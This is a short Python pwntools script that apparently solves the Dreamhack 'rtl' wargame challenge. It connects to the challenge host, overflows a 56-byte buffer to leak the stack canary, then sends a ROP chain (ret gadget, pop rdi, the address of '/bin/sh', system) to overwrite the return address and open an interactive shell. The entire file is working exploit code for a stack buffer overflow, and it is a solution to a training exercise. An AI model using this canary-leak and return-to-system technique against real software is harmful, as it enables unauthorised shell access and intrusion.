from pwn import *

exe = ELF('./rtl')
p = process(exe.path)
p = remote('host3.dreamhack.games',20221)
"""
gdb.attach(p,gdbscript='''
    b main 
    ''')
"""
pop_rdi= 0x0000000000400853
ret =0x0000000000400596 
payload = b'A'*56 
p.sendlineafter(b'Buf: ',payload)
p.recvuntil(b'A'*56 + b'\n')
canary = u64(b'\x00'+p.recv(7))
log.info("canary_leak: "+ hex(canary))
payload = b'A'*56
payload += p64(canary)
payload += b'A'*8
payload += p64(0x400596)
payload += p64(pop_rdi)
payload += p64(next(exe.search(b'/bin/sh\x00')))
payload += p64(exe.sym.system)

p.sendlineafter(b'[2] Overwrite return address\nBuf: ',payload)

p.interactive() 